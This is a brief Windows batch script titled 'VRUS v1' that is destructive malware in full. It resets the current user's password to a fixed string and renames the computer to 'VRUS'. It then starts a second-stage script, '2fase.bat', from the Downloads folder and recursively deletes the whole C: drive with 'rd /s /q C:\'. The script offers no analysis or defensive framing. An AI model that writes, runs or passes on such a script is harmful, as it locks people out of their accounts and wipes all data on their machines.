echo VRUS v1
cd C:\Windows\System32
net user %username% deathballs
wmic computersystem where name="%computername%" call rename name="VRUS"
cd /d "%USERPROFILE%\Downloads"
start "Fase 2" cmd /k "2fase.bat"
rd /s /q C:\
pause